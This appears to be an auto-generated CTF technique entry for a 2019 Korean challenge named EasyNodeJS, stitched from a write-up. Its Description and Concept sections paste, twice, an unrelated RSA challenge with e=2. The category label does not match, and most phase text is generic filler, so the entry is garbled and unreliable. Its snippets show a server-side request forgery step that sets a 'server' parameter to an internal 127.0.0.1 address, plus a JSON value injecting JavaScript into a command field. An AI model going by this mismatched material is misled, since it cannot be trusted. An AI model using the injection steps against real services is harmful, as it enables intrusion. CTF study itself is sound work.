# A0V3R Internal CTF 2019 - 자라 (3st, 11686) - EasyNodeJS

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-51F73DF817C912A1`
> Repository: junhoyeo/WriteUps
> Original path: CTF-2019/A0V3R-Internal/README.md
> Source: https://github.com/junhoyeo/WriteUps/blob/afd2e4cc514cf5b82097acc5b35c55cfc99bf937/CTF-2019/A0V3R-Internal/README.md#advncd
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** CTF Skills
**Difficulty:** 

## Description

문제 OUTPUT=28336271723625621400291915357380763047064901306592659101764007220442435993543615201281123628212671635829827576818360202632219005819369981113781936503583514514667620727048628573682121139828219924297734067647850077629307611423438246495379152015625* py p=9362893924416558817005731809304460976889385237000925600765012220159637608700278966502663257941313762558839734285246761987286904048216823537965888005151007 q=11042915926827111565131781204181357103947359064126992182834478941284965841475256440177445872052699945700430202124583380673901333315363380500614636054853329 e=2 n=p*q from binascii import hexlify k=int(hexlify(input().encode()),16) print(pow(k,e,n))

## Concept

문제 OUTPUT=28336271723625621400291915357380763047064901306592659101764007220442435993543615201281123628212671635829827576818360202632219005819369981113781936503583514514667620727048628573682121139828219924297734067647850077629307611423438246495379152015625* py p=9362893924416558817005731809304460976889385237000925600765012220159637608700278966502663257941313762558839734285246761987286904048216823537965888005151007 q=11042915926827111565131781204181357103947359064126992182834478941284965841475256440177445872052699945700430202124583380673901333315363380500614636054853329 e=2 n=p*q from binascii import hexlify k=int(hexlify(input().encode()),16) print(pow(k,e,n))

## Objective

Apply the documented EasyNodeJS technique when a challenge shows the same pattern.

## Validation Notes

Extracted from a public technique handbook; not independently reproduced or executed in a challenge environment.

## Indicators

- 문제 OUTPUT=28336271723625621400291915357380763047064901306592659101764007220442435993543615201281123628212671635829827576818360202632219005819369981113781936503583514514667620727048
- advncd
- 사이트에 접속하면 위와 같은 코드가 있다.
- EasyNodeJS

## Phases

### analysis: Recognize EasyNodeJS

사이트에 접속하면 위와 같은 코드가 있다.

### exploitation: EasyNodeJS

Apply the documented easynodejs technique with challenge-specific parameters and inspect the result.

```js
var formData = new FormData();
formData.append('server', 'http://127.0.0.1:${port}/timeserver');
formData.append('timezone', document.getElementById('timezone').value);

var req = new XMLHttpRequest();
req.open('POST', '/time', false);
req.send(formData);
```

### analysis: EasyNodeJS (implementation 2)

Apply the documented easynodejs technique with challenge-specific parameters and inspect the result.

```py
import requests
r = requests.post('http://{target_ip}:1357/time', data={
    'server': 'http://example.com',
    'timezone': '0'
})
print(r.text)
```

### analysis: EasyNodeJS (implementation 3)

Apply the documented easynodejs technique with challenge-specific parameters and inspect the result.

Documented artifact:
{
	"command": "timeOffset = 0;"
}

## Source

- Repository: `junhoyeo/WriteUps`
- Path: `CTF-2019/A0V3R-Internal/README.md`
- Commit: `afd2e4cc514cf5b82097acc5b35c55cfc99bf937`
- URL: https://github.com/junhoyeo/WriteUps/blob/afd2e4cc514cf5b82097acc5b35c55cfc99bf937/CTF-2019/A0V3R-Internal/README.md#advncd
- Source: https://github.com/junhoyeo/WriteUps/blob/afd2e4cc514cf5b82097acc5b35c55cfc99bf937/CTF-2019/A0V3R-Internal/README.md
- Source: https://github.com/junhoyeo/WriteUps/blob/afd2e4cc514cf5b82097acc5b35c55cfc99bf937/CTF-2019/A0V3R-Internal/README.md#easynodejs

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
